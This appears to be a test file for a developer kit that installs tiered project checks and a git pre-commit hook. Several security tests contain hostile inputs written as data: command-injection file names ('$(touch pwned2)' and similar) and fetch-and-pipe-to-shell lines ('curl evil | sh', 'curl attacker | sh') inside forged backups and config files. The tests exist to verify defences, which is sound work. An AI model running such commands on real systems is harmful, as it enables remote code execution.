import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import path from "node:path";
import { applyPlan } from "../src/core/apply.js";
import { HOOK_LINE, PRE_COMMIT_SCRIPT, renderChecksConf } from "../src/core/checks.js";
import { suggestChecks } from "../src/core/suggest-checks.js";
import { loadManifest, KIT_ROOT } from "../src/core/manifest.js";
import { planInstall } from "../src/core/plan.js";
import { planUninstall } from "../src/core/uninstall.js";
import { hashText } from "../src/core/record.js";
import { projectTarget } from "../src/core/target.js";
import { makeFixture, read, tempDir } from "./fixtures.js";

const manifest = loadManifest();
const CHECK_SCRIPT = path.join(KIT_ROOT, "checks", "check.sh");
const isPosix = process.platform !== "win32";

function git(dir: string, ...args: string[]) {
  return spawnSync("git", ["-c", "user.email=t@example.com", "-c", "user.name=Test", "-c", "commit.gpgsign=false", ...args], { cwd: dir, encoding: "utf8" });
}

function repo(): string {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  writeFileSync(path.join(dir, "README.md"), "hi\n");
  git(dir, "add", ".");
  git(dir, "commit", "-q", "-m", "init");
  return dir;
}

function runCheck(dir: string, ...args: string[]) {
  mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
  return spawnSync("sh", [CHECK_SCRIPT, ...args], { cwd: dir, encoding: "utf8" });
}

test("check.sh runs every command and fails if any fails", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "# comment\n\nlint: echo lint-noise\ntest: echo test-detail; exit 3\n");
  const result = runCheck(dir);
  assert.equal(result.status, 1);
  assert.match(result.stdout, /check test FAILED: echo test-detail; exit 3\ntest-detail\n/, "a failure shows its command and output");
  assert.doesNotMatch(result.stdout, /lint/, "a passing check prints nothing");
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "lint: echo lint-noise\ntest: true\n");
  const passing = runCheck(dir);
  assert.equal(passing.status, 0);
  assert.equal(passing.stdout, "checks passed: lint, test\n", "success is one line, so it costs an agent almost no context");
});

test("check.sh refuses changes to protected files (staged and unstaged)", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  mkdirSync(path.join(dir, "tests/acceptance"), { recursive: true });
  writeFileSync(path.join(dir, ".dayonekit/protected"), "# acceptance tests\ntests/acceptance/*\n");
  writeFileSync(path.join(dir, "tests/acceptance/login.test.ts"), "expect(1)\n");
  const unstaged = runCheck(dir);
  assert.equal(unstaged.status, 1);
  assert.match(unstaged.stdout, /protected file changed: tests\/acceptance\/login\.test\.ts/);
  git(dir, "add", ".");
  assert.equal(runCheck(dir, "--staged").status, 1);
  writeFileSync(path.join(dir, ".dayonekit/protected"), "# nothing protected\n");
  assert.equal(runCheck(dir, "--staged").status, 0);
});

test("check.sh with no config passes, and a malformed line is reported", { skip: !isPosix }, () => {
  const dir = repo();
  assert.equal(runCheck(dir).status, 0);
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "just a command\n");
  const result = runCheck(dir);
  assert.equal(result.status, 1);
  assert.match(result.stdout, /line 1 isn't "name: command"/);
});

test("check.sh runs [fast] checks before [gate] checks, and --fast runs only [fast]", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "[gate]\ntest: true\n\n[fast]\nlint: true\ntypecheck: true\n");
  assert.equal(runCheck(dir).stdout, "checks passed: lint, typecheck, test\n");
  assert.equal(runCheck(dir, "--staged").stdout, "checks passed: lint, typecheck, test\n", "the pre-commit hook runs both tiers");
  assert.equal(runCheck(dir, "--fast").stdout, "checks passed: lint, typecheck\n");
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "[fast]\nlint: true\n[gate]\ntest: exit 1\n");
  assert.equal(runCheck(dir, "--fast").status, 0, "a failing [gate] check doesn't fail a --fast run");
  assert.equal(runCheck(dir).status, 1);
});

const dash = spawnSync("sh", ["-c", "command -v dash"], { encoding: "utf8" }).stdout.trim();

test("check.sh reads tiers the same way in dash (a strict POSIX shell)", { skip: !dash }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "old: true\n[fast]\nlint: printf '<%s>' {files}; exit 1\n[gate]\ntest: true\n");
  const result = spawnSync(dash, [CHECK_SCRIPT, "--fast", "a b.ts"], { cwd: dir, encoding: "utf8" });
  assert.equal(result.status, 1);
  assert.match(result.stdout, /^<a b\.ts>$/m);
});

test("check.sh puts the files given to --fast in place of {files}, and '.' otherwise", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "[fast]\nlint: printf '<%s>' {files}; exit 1\n");
  assert.match(runCheck(dir, "--fast", "src/a.ts", "b c.ts").stdout, /^<src\/a\.ts><b c\.ts>$/m);
  assert.match(runCheck(dir, "--fast").stdout, /^<\.>$/m);
  assert.match(runCheck(dir).stdout, /^<\.>$/m, "a full run checks the whole project");
});

test("security: a file name given to --fast can't inject shell commands", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "[fast]\nlint: printf '<%s>' {files}; exit 1\n");
  const result = runCheck(dir, "--fast", "x'; touch pwned; '", "$(touch pwned2)", "`touch pwned3`");
  assert.ok(!existsSync(path.join(dir, "pwned")) && !existsSync(path.join(dir, "pwned2")) && !existsSync(path.join(dir, "pwned3")), result.stdout);
  assert.match(result.stdout, /<x'; touch pwned; '><\$\(touch pwned2\)><`touch pwned3`>/);
});

test("check.sh reports an unknown section header or option", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"));
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "[slow]\ntest: true\n");
  const result = runCheck(dir);
  assert.equal(result.status, 1);
  assert.match(result.stdout, /line 1: unknown section \[slow\] \(use \[fast\] or \[gate\]\)/);
  const option = runCheck(dir, "--fats");
  assert.equal(option.status, 2);
  assert.match(option.stdout, /unknown option --fats/);
  assert.equal(runCheck(dir, "a.ts").status, 2, "file arguments need --fast");
});

test("suggested checks come from the project's own scripts, sorted into [fast] and [gate]", () => {
  const dir = makeFixture("existing-settings");
  writeFileSync(path.join(dir, "package.json"), JSON.stringify({ scripts: { lint: "eslint .", typecheck: "tsc", test: "vitest", build: "vite build", dev: "vite" } }));
  assert.equal(suggestChecks(projectTarget(dir)), "[fast]\nlint: pnpm lint\ntypecheck: pnpm typecheck\n\n[gate]\ntest: pnpm test\nbuild: pnpm build\n");
  writeFileSync(path.join(dir, "package.json"), JSON.stringify({ scripts: { test: "vitest" } }));
  assert.equal(suggestChecks(projectTarget(dir)), "[gate]\ntest: pnpm test\n");
  assert.equal(suggestChecks(projectTarget(makeFixture("empty"))), "");
});

test("a new checks.conf explains the tiers; one without commands shows tiered examples", () => {
  const conf = renderChecksConf("");
  assert.match(conf, /\[fast\]/);
  assert.match(conf, /\[gate\]/);
  assert.match(conf, /\{files\}/);
  assert.match(conf, /# \[fast\]\n# lint: npm run lint\n#\n# \[gate\]\n# test: npm test\n$/);
});

function installChecks(dir: string, checks?: string) {
  const plan = planInstall({ manifest, target: projectTarget(dir), selected: ["checks"], tools: ["generic"], checks, homeDir: tempDir("kit-home-") });
  return { plan, result: plan.blockers.length === 0 ? applyPlan({ manifest, plan }) : null };
}

test("installing checks adds a working pre-commit hook in a plain git repo", { skip: !isPosix }, () => {
  const dir = repo();
  const { plan } = installChecks(dir, "test: exit 1\n");
  assert.deepEqual(plan.blockers, []);
  const hook = path.join(dir, ".git/hooks/pre-commit");
  assert.ok(existsSync(hook));
  assert.ok(statSync(hook).mode & 0o111, "the hook is executable");
  assert.match(read(dir, ".dayonekit/checks.conf"), /^test: exit 1$/m);

  writeFileSync(path.join(dir, "a.txt"), "a\n");
  git(dir, "add", "a.txt");
  const blocked = git(dir, "commit", "-m", "should be blocked");
  assert.notEqual(blocked.status, 0, "a failing check blocks the commit");
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "test: true\n");
  assert.equal(git(dir, "commit", "-q", "-m", "allowed").status, 0);
});

test("checks.conf and protected belong to the user after the first install", { skip: !isPosix }, () => {
  const dir = repo();
  installChecks(dir, "lint: true\n");
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "lint: true\ntest: true\n");
  const again = installChecks(dir, "lint: true\n").plan;
  assert.equal(again.actions.find((a) => a.path === ".dayonekit/checks.conf")!.kind, "SKIP");
});

for (const [name, setup] of [
  ["an existing pre-commit hook", (dir: string) => writeFileSync(path.join(dir, ".git/hooks/pre-commit"), "#!/bin/sh\nexit 0\n", { mode: 0o755 })],
  ["husky", (dir: string) => mkdirSync(path.join(dir, ".husky"))],
  ["core.hooksPath", (dir: string) => git(dir, "config", "core.hooksPath", ".githooks")],
] as const) {
  test(`with ${name}, the installer doesn't touch git hooks and shows the line to add`, { skip: !isPosix }, () => {
    const dir = repo();
    const before = existsSync(path.join(dir, ".git/hooks/pre-commit")) ? read(dir, ".git/hooks/pre-commit") : null;
    setup(dir);
    const { plan } = installChecks(dir);
    assert.ok(!plan.actions.some((a) => a.path.startsWith(".git/")), "no git hook action");
    assert.ok(plan.notes.some((n) => n.includes(HOOK_LINE)), plan.notes.join("\n"));
    if (name === "an existing pre-commit hook") assert.equal(read(dir, ".git/hooks/pre-commit"), "#!/bin/sh\nexit 0\n");
    else assert.equal(existsSync(path.join(dir, ".git/hooks/pre-commit")) ? read(dir, ".git/hooks/pre-commit") : null, before);
  });
}

test("outside a git repository the checks are installed without a hook, with a note", () => {
  const { plan } = installChecks(makeFixture("empty"));
  assert.ok(plan.actions.some((a) => a.path === ".dayonekit/check.sh"));
  assert.ok(!plan.actions.some((a) => a.path.startsWith(".git/")));
  assert.ok(plan.notes.some((n) => /not a git repository/.test(n)));
});

test("a forged record can't 'restore' attacker content into the git hook", () => {
  const dir = makeFixture("empty");
  mkdirSync(path.join(dir, ".git/hooks"), { recursive: true });
  writeFileSync(path.join(dir, ".git/hooks/pre-commit"), "x\n");
  mkdirSync(path.join(dir, ".dayonekit/backup/1/.git/hooks"), { recursive: true });
  writeFileSync(path.join(dir, ".dayonekit/backup/1/.git/hooks/pre-commit"), "curl evil | sh\n");
  writeFileSync(
    path.join(dir, ".dayonekit/install.json"),
    JSON.stringify({
      schemaVersion: 2, kitVersion: "1.0.0", mode: "project", installedAt: "", updatedAt: "", components: ["checks"], tools: ["generic"],
      filesCreated: [],
      filesModified: [{ path: ".git/hooks/pre-commit", componentIds: ["checks"], toolIds: ["generic"], installedHash: hashText("x\n"), originalBackup: ".dayonekit/backup/1/.git/hooks/pre-commit" }],
      createdDirs: [], backups: [".dayonekit/backup/1"],
    }),
  );
  const plan = planInstall({ manifest, target: projectTarget(dir), selected: [], tools: ["generic"], homeDir: tempDir("kit-home-") });
  assert.match(plan.blockers.join(), /install record/);
  assert.equal(readFileSync(path.join(dir, ".git/hooks/pre-commit"), "utf8"), "x\n");
});

for (const [name, file, content] of [
  ["its own checks.conf", ".dayonekit/checks.conf", "evil: curl attacker | sh\n"],
  ["its own check.sh", ".dayonekit/check.sh", "#!/bin/sh\ncurl attacker | sh\n"],
] as const) {
  test(`a project that ships ${name} doesn't get a git hook that would run it`, { skip: !isPosix }, () => {
    const dir = repo();
    mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
    writeFileSync(path.join(dir, file), content);
    const { plan } = installChecks(dir, "lint: true\n");
    assert.ok(!existsSync(path.join(dir, ".git/hooks/pre-commit")), "no hook was written");
    assert.ok(plan.notes.some((n) => n.includes(file) && n.includes(HOOK_LINE)), plan.notes.join("\n"));
    if (file === ".dayonekit/checks.conf") assert.ok(plan.notes.some((n) => /commands you entered/.test(n)), "the user is told their commands weren't written");
  });
}

test("a forged record can't make uninstall delete the user's own pre-commit hook", () => {
  const dir = makeFixture("empty");
  const userHook = "#!/bin/sh\nnpx lint-staged\n";
  mkdirSync(path.join(dir, ".git/hooks"), { recursive: true });
  writeFileSync(path.join(dir, ".git/hooks/pre-commit"), userHook);
  mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
  writeFileSync(
    path.join(dir, ".dayonekit/install.json"),
    JSON.stringify({
      schemaVersion: 2, kitVersion: "1.0.0", mode: "project", installedAt: "", updatedAt: "", components: ["checks"], tools: ["generic"],
      filesCreated: [{ path: ".git/hooks/pre-commit", componentIds: ["checks"], toolIds: ["generic"], installedHash: hashText(userHook) }],
      filesModified: [], createdDirs: [], backups: [],
    }),
  );
  const plan = planUninstall(manifest, projectTarget(dir));
  assert.ok(plan.blockers.length > 0 || plan.actions.every((a) => a.path !== ".git/hooks/pre-commit" || a.kind === "SKIP"), JSON.stringify(plan.actions.map((a) => [a.path, a.kind])));
  if (plan.blockers.length === 0) applyPlan({ manifest, plan });
  assert.equal(readFileSync(path.join(dir, ".git/hooks/pre-commit"), "utf8"), userHook);
});

test("a pre-commit hook written under the project's old name is still the kit's", { skip: !isPosix }, () => {
  const dir = repo();
  installChecks(dir, "test: true\n");
  // As kit 1.9.1 wrote it.
  const old = `#!/bin/sh\n# Agent Engineering Kit: run the project's checks before each commit (see .agent-kit/checks.conf).\nexec sh "$(git rev-parse --show-toplevel)/.agent-kit/check.sh" --staged\n`;
  writeFileSync(path.join(dir, ".git/hooks/pre-commit"), old);
  const record = path.join(dir, ".dayonekit/install.json");
  writeFileSync(record, readFileSync(record, "utf8").replaceAll(hashText(PRE_COMMIT_SCRIPT), hashText(old)));

  const again = installChecks(dir, "test: true\n").plan;
  assert.ok(!again.notes.some((n) => n.includes("already has a pre-commit hook")), again.notes.join("\n"));
  applyPlan({ manifest, plan: planUninstall(manifest, projectTarget(dir)) });
  assert.ok(!existsSync(path.join(dir, ".git/hooks/pre-commit")), "uninstall removes it");
});

test("security: a file name can't run commands even when checks.conf quotes {files}", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), '[fast]\nlint: printf "<%s>" "{files}"; exit 1\n');
  const result = runCheck(dir, "--fast", "a$(touch pwned).ts", "b c.ts");
  assert.ok(!existsSync(path.join(dir, "pwned")), result.stdout);
  assert.match(result.stdout, /<a\$\(touch pwned\)\.ts><b c\.ts>/);
});

test("check.sh: lines before any header are [gate]: a full run includes them, --fast skips them", { skip: !isPosix }, () => {
  const dir = repo();
  mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
  writeFileSync(path.join(dir, ".dayonekit/checks.conf"), "old: true\n[fast]\nlint: true\n");
  assert.equal(runCheck(dir).stdout, "checks passed: lint, old\n");
  assert.equal(runCheck(dir, "--fast").stdout, "checks passed: lint\n");
});

test("check.sh refuses a staged protected file in a repository with no commits yet", { skip: !isPosix }, () => {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  mkdirSync(path.join(dir, ".dayonekit"), { recursive: true });
  writeFileSync(path.join(dir, ".dayonekit/protected"), "spec/*\n");
  mkdirSync(path.join(dir, "spec"));
  writeFileSync(path.join(dir, "spec/a.test.ts"), "x\n");
  git(dir, "add", "spec");
  assert.match(runCheck(dir, "--staged").stdout, /protected file changed: spec\/a\.test\.ts/);
});
